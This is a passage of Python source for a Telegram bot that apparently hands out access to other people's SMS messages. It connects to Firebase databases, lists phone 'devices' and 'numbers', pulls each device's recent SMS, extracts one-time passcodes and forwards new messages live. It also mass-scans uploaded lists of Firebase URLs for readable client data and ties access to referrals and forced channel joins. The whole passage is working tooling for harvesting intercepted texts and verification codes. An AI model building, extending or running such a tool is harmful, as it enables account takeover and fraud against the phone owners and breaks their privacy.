            parse_mode="Markdown", reply_markup=admin_gift_kb())
        return

    if data == "admin_toggle_maintenance":
        maintenance_mode = not maintenance_mode
        _save_maintenance_mode()
        notice = (_bold_blockquote("🛠️ 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗡 ⚙️")
                  if maintenance_mode
                  else _bold_blockquote("✅ 𝗕𝗢𝗧 𝗠𝗔𝗜𝗡𝗧𝗘𝗡𝗔𝗡𝗖𝗘 𝗠𝗢𝗗𝗘 𝗢𝗙𝗙"))
        sent = failed = 0
        for target_uid in list(known_users):
            try:
                await context.bot.send_message(chat_id=target_uid,
                                                text=notice, parse_mode="HTML")
                sent += 1
            except Exception as exc:
                failed += 1
                logger.info("maintenance notice failed for %s: %s", target_uid, exc)
        await _safe_edit_callback_message(q, 
            f"{notice}\n\n📨 Sent: {sent}\n❌ Failed: {failed}",
            parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    if data == "admin_toggle_captcha":
        captcha_enabled = not captcha_enabled
        _save_captcha_enabled()
        await _safe_edit_callback_message(q, 
            f"🔐 Captcha: {'ON' if captcha_enabled else 'OFF'}",
            reply_markup=admin_panel_kb())
        return

    if data == "admin_back":
        context.user_data.pop("admin_action", None)
        await _safe_edit_callback_message(q, 
            "🛠 *Admin Panel*\n\nSelect an action:",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return


    if data == "admin_health":
        await _safe_edit_callback_message(q, 
            _build_system_health_text(),
            parse_mode="HTML",
            reply_markup=admin_back_kb(),
        )
        return

    if data == "admin_stats":
        await refresh_global_device_cache()
        per_fb = global_device_cache.get("per_fb", {}) or {}
        fb_lines = []
        for _, tag in global_fb_list[:20]:
            c = per_fb.get(tag) or {}
            fb_lines.append(
                f"• `{tag}`: 🟢{int(c.get('online', 0))} 🔴{int(c.get('offline', 0))} "
                f"| 🆕{int(c.get('fresh', 0))} 📜{int(c.get('old', 0))}"
            )
        if len(global_fb_list) > 20:
            fb_lines.append(f"... +{len(global_fb_list) - 20} more panels")
        fb_summary = "\n".join(fb_lines) if fb_lines else "None"
        await _safe_edit_callback_message(q, 
            "📊 *Bot Statistics*\n\n"
            f"👥 Total users: `{len(known_users)}`\n"
            f"🔗 Firebases: `{len(global_fb_list)}`\n"
            f"🆕 Fresh Numbers: `{global_device_cache.get('fresh_count', 0)}`\n"
            f"📜 Old Numbers: `{global_device_cache.get('old_count', 0)}`\n"
            f"🔗 Force-join channels: `{len(REQUIRED_CHANNELS)}`\n"
            f"💾 Active sessions: `{len(user_sessions)}`\n"
            f"📨 Active SMS monitors: `{len(sms_monitor_tasks)}`\n"
            f"🔐 Captcha: `{'ON' if captcha_enabled else 'OFF'}`\n\n"
            f"*Per Firebase (Fresh / Old):*\n{fb_summary}",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_add_firebase":
        if len(global_fb_list) >= MAX_FIREBASES:
            await q.answer(f"Max {MAX_FIREBASES} Firebase allowed.", show_alert=True)
            return
        context.user_data["admin_action"] = "add_firebase"
        await _safe_edit_callback_message(q, 
            "➕ *Add Firebase*\n\n"
            "Firebase Realtime Database URL bhejein.\n"
            "Example: `https://xxx-default-rtdb.firebaseio.com`",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_manage_fb":
        await _admin_show_firebases(q)
        return

    if data.startswith("admin_fb_refresh:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            _, tag = global_fb_list[idx]
            await _safe_edit_callback_message(q, f"⏳ Refreshing `{tag}`...", parse_mode="Markdown")
            await refresh_global_device_cache()
            _last_refresh_time = time.monotonic()
            text = _build_admin_fb_text()
            await _safe_edit_callback_message(q, text, parse_mode="Markdown",
                                      reply_markup=admin_firebases_kb())
            await _start_admin_panel_live_task(
                context.bot, uid, q.message.chat_id, q.message.message_id)
        except Exception as e:
            logger.error("admin_fb_refresh: %s", e)
            await _safe_edit_callback_message(q, "❌ Refresh failed.",
                                      reply_markup=admin_firebases_kb())
        return

    if data.startswith("admin_fb_delete:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            removed = global_fb_list.pop(idx)
            _retag_global_firebases()
            _save_global_firebases()
            await refresh_global_device_cache()
            await _safe_edit_callback_message(q, 
                f"🗑 *Deleted*\n\nRemoved: `{removed[1]}`\n"
                f"Remaining: {len(global_fb_list)}/{MAX_FIREBASES}",
                parse_mode="Markdown", reply_markup=admin_firebases_kb())
        except Exception as e:
            logger.error("admin_fb_delete: %s", e)
            await q.answer("Delete failed.", show_alert=True)
        return

    if data.startswith("admin_fb_info:"):
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(global_fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            _, tag = global_fb_list[idx]
            per_fb = global_device_cache.get("per_fb", {}) or {}
            counts = per_fb.get(tag) or {}
            online = int(counts.get("online", 0))
            offline = int(counts.get("offline", 0))
            fresh = int(counts.get("fresh", 0))
            old = int(counts.get("old", 0))
            await _safe_edit_callback_message(q, 
                f"📋 *{tag}*\n\n"
                f"🟢 Online: `{online}`\n🔴 Offline: `{offline}`\n"
                f"🆕 Fresh Numbers: `{fresh}`\n📜 Old Numbers: `{old}`\n"
                f"📊 Total Devices: `{online + offline}`\n"
                f"🕒 `{global_device_cache.get('updated_at', '')}`",
                parse_mode="Markdown", reply_markup=admin_firebases_kb())
        except Exception as e:
            logger.error("admin_fb_info: %s", e)
            await q.answer("Load failed.", show_alert=True)
        return

    if data == "admin_channels":
        if REQUIRED_CHANNELS:
            lines = ["📋 *Force-Join Channels*\n"]
            for i, channel in enumerate(REQUIRED_CHANNELS, 1):
                lines.append(f"{i}. `{channel.get('label', channel.get('id'))}`")
            text = "\n".join(lines)
        else:
            text = "📋 *Force-Join Channels*\n\nNo channels configured."
        await _safe_edit_callback_message(q, text, parse_mode="Markdown",
                                  reply_markup=admin_channels_kb())
        return

    if data == "admin_add_channel":
        context.user_data["admin_action"] = "add_channel"
        await _safe_edit_callback_message(q, 
            "➕ *Add Force-Join Channel*\n\n"
            "Channel username bhejein, example: `@mychannel`\n"
            "Bot ko us channel ka administrator hona chahiye.",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data == "admin_broadcast":
        context.user_data["admin_action"] = "broadcast"
        await _safe_edit_callback_message(q, 
            "📢 *Broadcast*\n\n"
            "Broadcast message bhejein. Sabhi users ko send hoga.",
            parse_mode="Markdown", reply_markup=admin_back_kb())
        return

    if data.startswith("admin_remove_channel:"):
        try:
            index = int(data.split(":", 1)[1])
            removed = REQUIRED_CHANNELS.pop(index)
            _save_required_channels()
            await _safe_edit_callback_message(q, 
                f"✅ Removed: `{removed.get('label', removed.get('id'))}`",
                parse_mode="Markdown", reply_markup=admin_channels_kb())
        except (ValueError, IndexError):
            await q.answer("Invalid channel.", show_alert=True)
        return


# ============================================================
# SMS VIEW
# ============================================================
async def _show_sms_safe(q, info: dict, device_id: str, updated_at: Optional[str] = None):
    fb_url = info.get("fb_url", "")
    real_cid = info.get("real_cid", device_id)
    tag = info.get("fb_tag", "?")

    if not fb_url:
        parsed_tag, parsed_cid = _parse_prefixed(device_id)
        fb_url = _find_fb_url_by_tag(q.from_user.id, parsed_tag)
        if not fb_url:
            await _safe_edit_callback_message(
                q,
                "❌ *Device info missing.*\n\nPlease tap REFRESH.",
                parse_mode="Markdown",
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("🔄 REFRESH", callback_data="scan_active")],
                    [InlineKeyboardButton("🎲 GENERATE AGAIN", callback_data="generate_number")],
                ]))
            return
        real_cid = parsed_cid
        tag = parsed_tag

    try:
        await _safe_edit_callback_message(q, "⏳ Fetching SMS...")
    except Exception:
        pass

    pairs = await fetch_last_sms(fb_url, real_cid, limit=FB_MESSAGES_LIMIT)

    if not pairs:
        await _safe_edit_callback_message(
            q,
            f"📭 *No SMS records found.*\n\n"
            f"🌐 Firebase: `{tag}`\n"
            f"📱 Device: `{real_cid}`",
            parse_mode="Markdown",
            reply_markup=sms_view_kb(device_id))
        return

    lines = [f"📩 LAST {len(pairs)} SMS", "",
             "━━━━━━━━━━━━━━━━━━━━━━━",
             f"🌐 Firebase: {tag}",
             f"📱 Device: {real_cid}",
             "━━━━━━━━━━━━━━━━━━━━━━━"]
    circled_numbers = ("①", "②", "③", "④", "⑤")
    for i, (ts_key, m) in enumerate(pairs, 1):
        sender = _extract_msg_sender(m)
        body = _extract_msg_body(m)
        when = _extract_msg_time(m, ts_key)
        otp = _extract_otp(body)
        if not body:
            body = "(no body)"
        number_label = circled_numbers[i - 1] if i <= len(circled_numbers) else f"{i}."

        if i > 1:
            lines.append("━━━━━━━━━━━━━━━━━━━━━━━")

        lines.extend(["",
                      f"{number_label} ᴅᴇᴠɪᴄᴇ ɴᴀᴍᴇ: {sender}",
                      f"⏱️ ᴛɪᴍᴇ: {when}",
                      "〰️〰️〰️〰️〰️〰️〰️〰️〰️〰️",
                      f"{_otp_short_message(sender, body)}"])
        if otp:
            lines.append(f"🔑 ᴏᴛᴘ: `{otp}`")
    if updated_at:
        lines.extend(["",
                      "━━━━━━━━━━━━━━━━━━━━━━━",
                      "𝗨𝗽𝗱𝗮𝘁𝗲𝗱",
                      "━━━━━━━━━━━━━━━━━━━━━━━"])
    text = "\n".join(lines)

    if len(text) > 3800:
        text = text[:3800] + "\n\n... (truncated - too many SMS)"

    await _safe_edit_callback_message(
        q, text, parse_mode="Markdown",
        reply_markup=sms_view_kb(device_id))


# ============================================================
# MENU CALLBACK
# ============================================================
async def menu_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    try:
        await q.answer()
    except Exception:
        pass

    if q.data == "user_my_account":
        await _safe_edit_callback_message(
            q,
            _build_my_account_text(q.from_user.id, q.from_user.first_name or 'User'),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [styled_button("🏆 TOP REFERRERS", "user_leaderboard", "primary")],
                [styled_button("🎲 GENERATE NUMBER", "generate_number", "success")],
            ]),
        )
        return

    if q.data == "user_redeem_prompt":
        context.user_data["awaiting_redeem"] = True
        await _safe_edit_callback_message(
            q,
            "🎟️ <b>REDEEM CODE</b>\n\nApna redeem code chat mein bhejein (e.g. <code>VIP5</code>):",
            parse_mode="HTML",
            reply_markup=connect_inline_kb(),
        )
        return

    if q.data == "user_leaderboard":
        await _safe_edit_callback_message(
            q,
            _build_leaderboard_text(),
            parse_mode="HTML",
            reply_markup=connect_inline_kb(),
        )
        return

    if q.data == "force_verify":
        await force_verify_callback(update, context)
        return
    try:
        await q.answer()
    except Exception:
        pass

    # --- CAPTCHA HANDLER ---
    if q.data.startswith("captcha_ans:"):
        parts = q.data.split(":")
        if len(parts) < 3:
            return
        try:
            chosen = int(parts[1])
            correct = int(parts[2])
        except ValueError:
            return
        uid = q.from_user.id
        first_name = q.from_user.first_name or 'User'

        if chosen == correct:
            verified_access_users.add(uid)
            context.user_data["force_join_verified"] = True
            context.user_data.pop("force_join_captcha", None)
            _ensure_user_record(uid)
            REFERRAL_DB[str(uid)]["captcha_verified"] = True
            _save_referral_db()
            try:
                await q.message.delete()
            except Exception:
                pass
            await _send_main_menu(context, q.message.chat_id, first_name, uid)
        else:
            await q.answer("❌ Wrong Answer! Try again.", show_alert=True)
            await _send_captcha_prompt(context, q.message.chat_id, uid, edit_query=q)
        return
    # --- CAPTCHA HANDLER END ---

    if not await _require_access(update, context, edit_target=q.message):
        uid_check = q.from_user.id
        if uid_check in sms_monitor_state and uid_check not in ADMIN_IDS:
            stop_sms_monitor(uid_check)
        return

    uid = q.from_user.id
    wait_m = _check_and_set_cooldown(uid)
    if wait_m > 0:
        try:
            await q.answer(f"⏳ {wait_m}s wait karo.", show_alert=False)
        except Exception:
            pass
        return
    touch_sms_monitor(uid)

    data = q.data
    sess = await _ensure_session(uid)

    if data == "manage_firebase":
        context.user_data["awaiting_url"] = False
        sess["awaiting_fb_add"] = False
        await _safe_edit_callback_message(q, 
            f"🔗 *Manage Firebase*\n\n"
            f"Connected: {len(sess.get('fb_list', []))}/{MAX_FIREBASES}\n"
            f"Choose an action:",
            parse_mode="Markdown", reply_markup=manage_fb_kb(uid))
        return

    if data == "menu_back":
        stop_sms_monitor(uid)
        context.user_data["awaiting_url"] = False
        sess["awaiting_fb_add"] = False
        if not sess.get("fb_list"):
            await _safe_edit_callback_message(
                q, "Hii 👋\n\nWelcome to Firebase Connector",
                reply_markup=connect_inline_kb())
            return
        await _safe_edit_callback_message(q, 
            f"🔗 *Connected Firebase*\n\n"
            f"📊 Total: {len(sess['fb_list'])}/{MAX_FIREBASES}\n\n"
            "Tap a Firebase to fetch online devices.",
            parse_mode="Markdown", reply_markup=manage_fb_kb(uid))
        return

    if data == "scan_active":
        stop_sms_monitor(uid)
        await _safe_edit_callback_message(q, "⏳ Scanning online devices...")
        await scan_and_show(update, context, edit_target=q.message)
        return

    if data == "device_list":
        touch_sms_monitor(uid)
        devs_map = sess.get("devices") or {}
        if len(devs_map) > 1:
            sess["current_device"] = ""
            await _show_cached_device_list(q, sess)
            return
        cached_pool = dict((global_device_cache.get("devices") or {}))
        if len(cached_pool) > 1:
            sess["devices"] = cached_pool
            sess["current_device"] = ""
            sess["online_count"] = len(cached_pool)
            sess["offline_count"] = 0
            sess["total_count"] = len(cached_pool)
            await _show_cached_device_list(q, sess)
            return
        stop_sms_monitor(uid)
        sess["current_device"] = ""
        await _safe_edit_callback_message(
            q,
            _bold_blockquote(build_welcome_caption_joined(q.from_user.first_name or "User", uid)),
            parse_mode="HTML",
            reply_markup=connect_inline_kb(),
        )
        return

    if data.startswith("scan_fb:"):
        stop_sms_monitor(uid)
        try:
            idx = int(data.split(":", 1)[1])
            if idx < 0 or idx >= len(sess.get("fb_list", [])):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            await _safe_edit_callback_message(q, "⏳ Scanning this Firebase...")
            await scan_and_show(update, context, edit_target=q.message, fb_idx=idx)
        except Exception as e:
            logger.error(f"scan firebase: {e}")
            await _safe_edit_callback_message(q, "❌ Scan failed. Please try again.")
        return

    if data.startswith("delete_fb:"):
        try:
            idx = int(data.split(":", 1)[1])
            fb_list = sess.get("fb_list", [])
            if idx < 0 or idx >= len(fb_list):
                await q.answer("Invalid Firebase.", show_alert=True)
                return
            removed = fb_list.pop(idx)
            fb_list = [(url, f"FB{i+1}") for i, (url, _) in enumerate(fb_list)]
            sess["fb_list"] = fb_list
            sess["active_fb_idx"] = min(sess.get("active_fb_idx", 0),
                                          max(0, len(fb_list) - 1))
            sess["devices"] = {}
            stop_sms_monitor(uid)
            await _safe_edit_callback_message(q, 
                f"🗑️ *Firebase Deleted*\n\n"
                f"Removed: `{removed[1]}`\n"
                f"Remaining: {len(fb_list)}/{MAX_FIREBASES}",
                parse_mode="Markdown",
                reply_markup=manage_fb_kb(uid) if fb_list else connect_inline_kb())
        except Exception as e:
            logger.error(f"delete firebase: {e}")
            await _safe_edit_callback_message(q, "❌ Delete failed.")
        return

    if data.startswith("fbnoop:"):
        try:
            idx = int(data.split(":", 1)[1])
            fb_list = sess.get("fb_list", [])
            if 0 <= idx < len(fb_list):
                sess["active_fb_idx"] = idx
                await q.answer(f"Opening {fb_list[idx][1]}...")
                await _safe_edit_callback_message(q, 
                    f"⏳ Scanning {fb_list[idx][1]} for online devices...",
                    parse_mode="Markdown")
                await scan_and_show(update, context, edit_target=q.message, fb_idx=idx)
            else:
                await q.answer("Invalid Firebase.", show_alert=True)
        except Exception as e:
            logger.error(f"open firebase: {e}")
            await q.answer("Firebase scan failed.", show_alert=True)
        return

    if data == "noop":
        await q.answer(f"Page {sess.get('device_page', 0)+1}")
        return

    if data.startswith("devpage:"):
        try:
            page = int(data.split(":", 1)[1])
            devices = sess.get("devices", {})
            items = list(devices.items())[:80]
            total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
            if page < 0 or page >= total_pages:
                await q.answer("Invalid page.", show_alert=True)
                return
            sess["device_page"] = page
            await _show_cached_device_list(q, sess)
        except Exception as e:
            logger.error(f"device page: {e}")
            await q.answer("Page change failed.", show_alert=True)
        return

    if data.startswith("dev:"):
        device_id = data.split(":", 1)[1]
        await _show_device_view(q, sess, device_id)
        return

    if data.startswith("sms_refresh:") or data.startswith("sms:"):
        device_id = data.split(":", 1)[1]
        info = sess.get("devices", {}).get(device_id, {})
        if not info:
            parsed_tag, parsed_cid = _parse_prefixed(device_id)
            fb_url = _find_fb_url_by_tag(uid, parsed_tag)
            if fb_url:
                info = {
                    "fb_url": fb_url,
                    "fb_tag": parsed_tag,
                    "real_cid": parsed_cid,
                    "phone": "",
                    "online": True,
                    "raw": {},
                }
                sess.setdefault("devices", {})[device_id] = info
            else:
                await q.answer("Device not found. Please REFRESH.", show_alert=True)
                return
        if data.startswith("sms_refresh:"):
            sess.setdefault("sms_last_updated", {})[device_id] = datetime.now().strftime("%I:%M %p")
        updated_at = sess.get("sms_last_updated", {}).get(device_id)
        await _show_sms_safe(q, info, device_id, updated_at=updated_at)
        return

    if data.startswith("smsmon_stop:"):
        stop_sms_monitor(uid)
        device_id = data.split(":", 1)[1]
        await _show_device_view(q, sess, device_id)
        return

    if data.startswith("smsmon:"):
        device_id = data.split(":", 1)[1]
        info = sess.get("devices", {}).get(device_id, {})
        if not info:
            parsed_tag, parsed_cid = _parse_prefixed(device_id)
            fb_url = _find_fb_url_by_tag(uid, parsed_tag)
            if fb_url:
                info = {
                    "fb_url": fb_url,
                    "fb_tag": parsed_tag,
                    "real_cid": parsed_cid,
                    "phone": "",
                    "online": True,
                    "raw": {},
                }
                sess.setdefault("devices", {})[device_id] = info
            else:
                await q.answer("Device not found.", show_alert=True)
                return
        phone = info.get("phone") or "N/A"
        stop_sms_monitor(uid)
        baseline_fingerprints = set()
        try:
            baseline_pairs = await fetch_last_sms(
                info.get("fb_url", ""), info.get("real_cid", device_id), limit=50)
            baseline_fingerprints = {
                _msg_fingerprint(key, message) for key, message in baseline_pairs}
        except Exception as exc:
            logger.warning("manual SMS baseline unavailable: %s", exc)
        start_sms_monitor(
            context.bot, uid, q.message.chat_id, device_id,
            baseline_fingerprints=baseline_fingerprints,
            fb_url=info.get("fb_url", ""))
        await _safe_edit_callback_message(q, 
            "📨 *SMS Monitor Started*\n\n"
            f"📱 *Device:* `{info.get('real_cid', device_id)}`\n"
            f"📞 *Number:* `{phone}`\n\n"
            "⏱️ *Duration:* 5 minutes\n"
            "⚡ *Speed:* 1 sec polling\n\n"
            "🔔 Har naya SMS turant yahan forward hoga.",
            parse_mode="Markdown",
            reply_markup=sms_monitor_kb(device_id))
        state = sms_monitor_state.get(uid)
        if state is not None:
            state["monitor_message_id"] = q.message.message_id
        return


# ============================================================
# SCAN HELPER
# ============================================================
async def scan_and_show(update, context, edit_target=None, fb_idx=None):
    uid = update.effective_user.id
    sess = user_sessions.get(uid)
    if not sess or not sess.get("fb_list"):
        if edit_target:
            await _safe_edit_msg_obj(edit_target, "⚠️ No Firebase connected. Send /start.")
        return
    if fb_idx is not None:
        sess["active_fb_idx"] = fb_idx
    prefetched = sess.pop("prefetched", {})
    devices_task = fetch_devices_all_firebases(
        sess["fb_list"], only_online=True, prefetched=prefetched)
    counts_task = fetch_counts_all_firebases(
        sess["fb_list"], prefetched=prefetched)
    devices, (online_count, offline_count, fresh_count, old_count, per_fb) = await asyncio.gather(
        devices_task, counts_task)
    online_count = len(devices)
    total_count = online_count + offline_count
    sess["devices"] = devices
    sess["mode"] = "online"
    sess["device_page"] = 0
    sess["online_count"] = online_count
    sess["offline_count"] = offline_count
    sess["fresh_count"] = fresh_count
    sess["old_count"] = old_count
    sess["total_count"] = total_count
    text = (f"📞 *DEVICES INFO*\n\n"
            f"🟢 ONLINE : {online_count}\n"
            f"🔴 OFFLINE : {offline_count}\n"
            f"🆕 FRESH : {fresh_count}\n"
            f"📜 OLD : {old_count}\n"
            f"📊 TOTAL : {total_count}\n"
            f"🔗 Firebase: {len(sess['fb_list'])}\n\n"
            "Tap a device below.")
    markup = (device_list_kb(devices, mode="online", page=0)
              if devices else firebase_connected_kb(uid))
    if edit_target:
        await _safe_edit_msg_obj(edit_target, text, parse_mode="Markdown", reply_markup=markup)
    else:
        await update.effective_message.reply_text(
            text, parse_mode="Markdown", reply_markup=markup)


# ============================================================
# MAINTENANCE LOOP
# ============================================================
async def _maintenance_loop(bot):
    bot = bot or bot_instance
    loop_count = 0
    while True:
        try:
            await asyncio.sleep(ACCESS_CHECK_INTERVAL)
            loop_count += 1
            if loop_count % max(1, CLEANUP_INTERVAL // ACCESS_CHECK_INTERVAL) == 0:
                gc.collect()
            if "_get_ram_usage_mb" in globals() and "send_admin_alert_and_backup" in globals():
                _cur_ram = _get_ram_usage_mb()
                _now_m = time.monotonic()
                if _cur_ram >= HIGH_RAM_ALERT_MB and (_now_m - _last_ram_alert_ts >= ALERT_COOLDOWN_SEC):
                    globals()["_last_ram_alert_ts"] = _now_m
                    asyncio.create_task(send_admin_alert_and_backup(bot, f"High RAM ({_cur_ram} MB)", include_backup=True))

            for uid, task in list(sms_monitor_tasks.items()):
                if task.done():
                    sms_monitor_tasks.pop(uid, None)
            for uid, task in list(admin_panel_live_tasks.items()):
                if task.done():
                    admin_panel_live_tasks.pop(uid, None)

            for uid in list(sms_monitor_state.keys()):
                if uid in ADMIN_IDS:
                    continue
                if not has_access(uid):
                    logger.info("[MONITOR] auto-stop uid=%s reason=access_expired", uid)
                    stop_sms_monitor(uid)
                    try:
                        await bot.send_message(
                            chat_id=uid,
                            text=_bold_blockquote(
                                "⛔ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n"
                                "⚠️ 𝗬𝗼𝘂𝗿 𝗮𝗰𝗰𝗲𝘀𝘀 𝗵𝗮𝘀 𝗲𝘅𝗽𝗶𝗿𝗲𝗱.\n\n"
                                "🔗 𝗥𝗲𝗳𝗲𝗿 𝗳𝗿𝗶𝗲𝗻𝗱𝘀 𝘁𝗼 𝗴𝗲𝘁 𝗺𝗼𝗿𝗲 𝗮𝗰𝗰𝗲𝘀𝘀.\n"
                                "📌 𝗦𝗲𝗻𝗱 /start 𝘁𝗼 𝗿𝗲𝘀𝘁𝗮𝗿𝘁."),
                            parse_mode="HTML",
                            reply_markup=connect_inline_kb())
                    except Exception as exc:
                        logger.info("could not notify revoked monitor %s: %s", uid, exc)

            if REQUIRED_CHANNELS:
                for uid in list(known_users):
                    joined, missing = await _check_required_channels(bot, uid)
                    previous = user_access_state.get(uid)
                    user_access_state[uid] = joined
                    if previous is True and not joined:
                        verified_access_users.discard(uid)
                        if uid in sms_monitor_state and uid not in ADMIN_IDS:
                            logger.info("[MONITOR] auto-stop uid=%s reason=channel_leave", uid)
                            stop_sms_monitor(uid)
                        referrer_id = await check_referred_user_left(uid)
                        if referrer_id:
                            try:
                                await bot.send_message(
                                    chat_id=referrer_id,
                                    text=_bold_blockquote(
                                        "⚠️ 𝗔𝗖𝗖𝗘𝗦𝗦 𝗥𝗘𝗩𝗢𝗞𝗘𝗗\n\n"
                                        "👤 𝗔 𝗿𝗲𝗳𝗲𝗿𝗿𝗲𝗱 𝘂𝘀𝗲𝗿 𝗹𝗲𝗳𝘁 𝘁𝗵𝗲 𝗰𝗵𝗮𝗻𝗻𝗲𝗹\n\n"
                                        "📌 𝗥𝗲𝗮𝘀𝗼𝗻 : Channel Leave\n\n"
                                        "🎁 𝗥𝗘𝗙𝗘𝗥 𝗔𝗚𝗔𝗜𝗡 𝗧𝗢 𝗚𝗘𝗧 𝗔𝗖𝗖𝗘𝗦𝗦"),
                                    parse_mode="HTML")
                            except Exception as exc:
                                logger.info(
                                    "could not notify referrer %s: %s", referrer_id, exc)
                            if referrer_id in sms_monitor_state and referrer_id not in ADMIN_IDS:
                                logger.info(
                                    "[MONITOR] auto-stop referrer uid=%s reason=referral_revoked",
                                    referrer_id)
                                stop_sms_monitor(referrer_id)
                        try:
                            await bot.send_message(
                                chat_id=uid,
                                text=_bold_blockquote(
                                    "⚠️ 𝗔𝗖𝗖𝗘𝗦𝗦 𝗥𝗘𝗦𝗧𝗥𝗜𝗖𝗧𝗘𝗗\n\n"
                                    "📌 𝗥𝗲𝗮𝘀𝗼𝗻 : Channel Leave\n\n"
                                    "🔗 𝗥𝗲𝗷𝗼𝗶𝗻 𝗮𝗹𝗹 𝗰𝗵𝗮𝗻𝗻𝗲𝗹𝘀 𝘁𝗼 𝗰𝗼𝗻𝘁𝗶𝗻𝘂𝗲."),
                                parse_mode="HTML",
                                reply_markup=_force_join_kb())
                            logger.info("access restricted uid=%s (channel leave)", uid)
                        except Exception as exc:
                            logger.info("could not notify restricted %s: %s", uid, exc)
        except asyncio.CancelledError:
            raise
        except Exception as e:
            logger.error(f"maintenance: {e}")


# ============================================================
# SHUTDOWN
# ============================================================
async def _post_stop(app):
    for task in list(sms_monitor_tasks.values()):
        if not task.done():
            task.cancel()
    if sms_monitor_tasks:
        await asyncio.gather(*sms_monitor_tasks.values(), return_exceptions=True)
    sms_monitor_tasks.clear()
    sms_monitor_state.clear()
    for task in list(admin_panel_live_tasks.values()):
        if not task.done():
            task.cancel()
    if admin_panel_live_tasks:
        await asyncio.gather(*admin_panel_live_tasks.values(), return_exceptions=True)
    admin_panel_live_tasks.clear()
    _save_all_data_single_file(force=True)
    await close_shared_session()
    gc.collect()
    logger.info("Monitor loops cancelled & resources cleaned.")


async def _telegram_error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    error = context.error
    err_name = type(error).__name__ if error else ""
    if err_name in ("NetworkError", "TimedOut", "ReadError", "ConnectError", "PoolTimeout"):
        logger.warning("transient network issue (%s): %s", err_name, error)
        return
    logger.error(
        "telegram handler error update=%s: %s",
        type(update).__name__, error,
        exc_info=(type(error), error, error.__traceback__) if error else None)


# ============================================================
# MAIN
# ============================================================

async def _probe_single_fb_fast(sess_http: aiohttp.ClientSession, base_url: str) -> Optional[str]:
    u = base_url.rstrip("/")
    for suffix in ("/clients.json?shallow=true", "/.json?shallow=true"):
        try:
            async with sess_http.get(u + suffix, timeout=aiohttp.ClientTimeout(total=1.8, connect=1.2)) as resp:
                if resp.status == 200:
                    data = await resp.json(content_type=None)
                    if isinstance(data, dict) and len(data) > 0:
                        return u
        except Exception:
            pass
    try:
        clients, _ = await asyncio.wait_for(_try_fetch_clients(sess_http, u), timeout=2.5)
        return u if clients else None
    except Exception:
        return None

async def validate_firebase_urls_fast(urls: List[str], concurrency: int = 80, batch_size: int = 200) -> List[str]:
    if not urls:
        return []
    sem = asyncio.Semaphore(max(1, concurrency))
    sess_http = await get_shared_session()
    valid_all: List[str] = []

    async def _check_one(u: str) -> Optional[str]:
        async with sem:
            return await _probe_single_fb_fast(sess_http, u)

    for i in range(0, len(urls), max(1, batch_size)):
        chunk = urls[i:i + batch_size]
        tasks = [asyncio.create_task(_check_one(u)) for u in chunk]
        try:
            res = await asyncio.gather(*tasks, return_exceptions=True)
            for r in res:
                if isinstance(r, str) and r:
                    valid_all.append(r)
        finally:
            for t in tasks:
                if not t.done():
                    t.cancel()
            await asyncio.gather(*tasks, return_exceptions=True)
        await asyncio.sleep(0.02)

    return valid_all

async def txt_firebase_doc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not user or user.id not in ADMIN_IDS:
        return
    doc = update.message.document if update.message else None
    if not doc:
        return
    fname = (doc.file_name or "").lower()
    if fname.endswith(".json"):
        context.user_data.pop("admin_action", None)
        tg_file = await doc.get_file()
        raw_bytes = await tg_file.download_as_bytearray()
        try:
            payload = json.loads(raw_bytes.decode("utf-8", errors="ignore"))
            info = restore_from_json_payload(payload)
            await refresh_global_device_cache()
            await update.message.reply_text(
                f"✅ *Backup Restored*\n\n• Firebases: `{info['firebases']}`\n• Users: `{info['users']}`\n• Banned: `{info['banned']}`\n• Referrals: `{info['referrals']}`",
                parse_mode="Markdown", reply_markup=admin_panel_kb()
            )
        except Exception as exc:
            await update.message.reply_text(f"❌ JSON restore failed: {exc}", reply_markup=admin_panel_kb())
        return
    if not fname.endswith(".txt"):
        return
    tg_file = await doc.get_file()
    raw_bytes = await tg_file.download_as_bytearray()
    raw_text = raw_bytes.decode("utf-8", errors="ignore")
    urls = extract_firebase_urls_any_format(raw_text)
    if not urls:
        await update.message.reply_text("⚠️ `.txt` file mein koi Firebase URL nahi mila.", reply_markup=admin_panel_kb())
        return
    status_m = await update.message.reply_text(f"⚡ Turbo scanning {len(urls)} Firebase URLs from `{doc.file_name}`...", parse_mode="Markdown")
    existing_set = {existing_u for existing_u, _ in global_fb_list}
    candidates = [u for u in urls if u not in existing_set]
    valid_urls = await validate_firebase_urls_fast(candidates, concurrency=60)
    added = []
    for u in valid_urls:
        if len(global_fb_list) >= MAX_FIREBASES:
            break
        tag = f"FB{len(global_fb_list) + 1}"
        global_fb_list.append((u, tag))
        added.append(tag)
    if added:
        _save_global_firebases()
        asyncio.create_task(refresh_global_device_cache())
    await status_m.edit_text(
        f"✅ *TXT Firebase Scan Complete*\n\n• File: `{doc.file_name}`\n• Detected URLs: `{len(urls)}`\n• Valid & Added: `{len(added)}` ({', '.join(added) if added else 'None'})",
        parse_mode="Markdown", reply_markup=admin_panel_kb()
    )



# ============================================================
# CONSOLIDATED SINGLE-FILE STORAGE + SAFE CACHE AUTO-CLEANER
# ============================================================
LEGACY_SIDE_FILES = [
    FORCE_JOIN_FILE,
